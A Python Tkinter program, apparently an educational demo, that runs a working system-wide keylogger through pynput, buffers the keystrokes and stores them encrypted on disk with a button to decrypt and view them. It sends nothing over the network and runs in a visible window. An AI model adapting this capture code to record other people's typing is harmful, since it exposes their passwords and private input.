import tkinter as tk
from pynput import keyboard
from datetime import datetime
from cryptography.fernet import Fernet
import os

# ---------------- Security Setup ---------------- #
KEY_FILE = "secret.key"
LOG_FILE = "keylog.enc"

def load_key():
    if not os.path.exists(KEY_FILE):
        key = Fernet.generate_key()
        with open(KEY_FILE, "wb") as f:
            f.write(key)
    else:
        with open(KEY_FILE, "rb") as f:
            key = f.read()
    return key

fernet = Fernet(load_key())

# ---------------- Keylogger Logic ---------------- #
listener = None
logging_active = False
buffer = ""

def on_press(key):
    global buffer
    if not logging_active:
        return

    try:
        buffer += key.char
    except AttributeError:
        buffer += f" [{key}] "

def start_logging():
    global listener, logging_active, buffer

    if logging_active:
        return

    buffer = ""
    logging_active = True
    status_label.config(text="Status: Logging (Stealth Mode)", fg="green")

    buffer += f"\n--- Logging started at {datetime.now()} ---\n"

    listener = keyboard.Listener(on_press=on_press)
    listener.start()

def stop_logging():
    global listener, logging_active, buffer

    if not logging_active:
        return

    logging_active = False
    status_label.config(text="Status: Stopped", fg="red")

    if listener:
        listener.stop()

    encrypted_data = fernet.encrypt(buffer.encode())
    with open(LOG_FILE, "ab") as f:
        f.write(encrypted_data + b"\n")

def decrypt_logs():
    if not os.path.exists(LOG_FILE):
        output_box.delete(1.0, tk.END)
        output_box.insert(tk.END, "No logs found.")
        return

    output_box.delete(1.0, tk.END)

    with open(LOG_FILE, "rb") as f:
        for line in f:
            try:
                decrypted = fernet.decrypt(line.strip()).decode()
                output_box.insert(tk.END, decrypted + "\n")
            except:
                pass

# ---------------- GUI ---------------- #
root = tk.Tk()
root.title("Secure Keylogger Simulation (Educational)")
root.geometry("550x400")

title = tk.Label(root, text="Secure Keylogger Simulation", font=("Arial", 16, "bold"))
title.pack(pady=10)

status_label = tk.Label(root, text="Status: Stopped", fg="red", font=("Arial", 11))
status_label.pack()

btn_frame = tk.Frame(root)
btn_frame.pack(pady=15)

tk.Button(btn_frame, text="Start Logging", width=15, command=start_logging).grid(row=0, column=0, padx=10)
tk.Button(btn_frame, text="Stop Logging", width=15, command=stop_logging).grid(row=0, column=1, padx=10)
tk.Button(btn_frame, text="Decrypt & View Logs", width=20, command=decrypt_logs).grid(row=0, column=2, padx=10)

output_box = tk.Text(root, height=12, width=65)
output_box.pack(pady=10)

info = tk.Label(
    root,
    text="• Logs are encrypted on disk\n• No live keystroke display (stealth mode)\n• Decryption requires local key",
    fg="gray",
    font=("Arial", 9)
)
info.pack(pady=5)

root.mainloop()
